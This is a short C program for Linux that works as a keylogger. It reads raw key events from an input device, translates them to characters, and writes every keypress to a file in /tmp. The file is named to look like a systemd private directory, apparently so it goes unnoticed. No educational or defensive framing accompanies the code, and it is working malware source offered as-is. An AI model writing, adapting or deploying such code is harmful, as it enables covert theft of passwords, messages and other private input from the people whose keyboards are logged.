#include <stdio.h>
#include <fcntl.h>
#include <unistd.h>
#include <linux/input.h>

const char *keymap[] = {
    [KEY_A] = "a", [KEY_B] = "b", [KEY_C] = "c", [KEY_D] = "d",
    [KEY_E] = "e", [KEY_F] = "f", [KEY_G] = "g", [KEY_H] = "h",
    [KEY_I] = "i", [KEY_J] = "j", [KEY_K] = "k", [KEY_L] = "l",
    [KEY_M] = "m", [KEY_N] = "n", [KEY_O] = "o", [KEY_P] = "p",
    [KEY_Q] = "q", [KEY_R] = "r", [KEY_S] = "s", [KEY_T] = "t",
    [KEY_U] = "u", [KEY_V] = "v", [KEY_W] = "w", [KEY_X] = "x",
    [KEY_Y] = "y", [KEY_Z] = "z",
    [KEY_1] = "1", [KEY_2] = "2", [KEY_3] = "3", [KEY_4] = "4",
    [KEY_5] = "5", [KEY_6] = "6", [KEY_7] = "7", [KEY_8] = "8",
    [KEY_9] = "9", [KEY_0] = "0",
    [KEY_SPACE] = " ", [KEY_ENTER] = "\n",
    [KEY_DOT] = ".", [KEY_COMMA] = ",", [KEY_MINUS] = "-",
    [KEY_SLASH] = "/", [KEY_SEMICOLON] = ";"
};

int main() {
    struct input_event ev;
    int fd = open("/dev/input/event3", O_RDONLY); // sesuaikan device
    if (fd == -1) { perror("Cannot open device"); return 1; }

    FILE *log = fopen("/tmp/systemd-private-11375432134567898765434567890", "w");
    if (!log) return 1;

    printf("Logging keys... (Ctrl+C to stop)\n");

    while (1) {
        read(fd, &ev, sizeof(struct input_event));
        if (ev.type == EV_KEY && ev.value == 1) { // key press
            if (ev.code < sizeof(keymap)/sizeof(keymap[0]) && keymap[ev.code]) {
                fprintf(log, "%s", keymap[ev.code]);
                fflush(log);
            }
        }
    }

    fclose(log);
    close(fd);
    return 0;
}
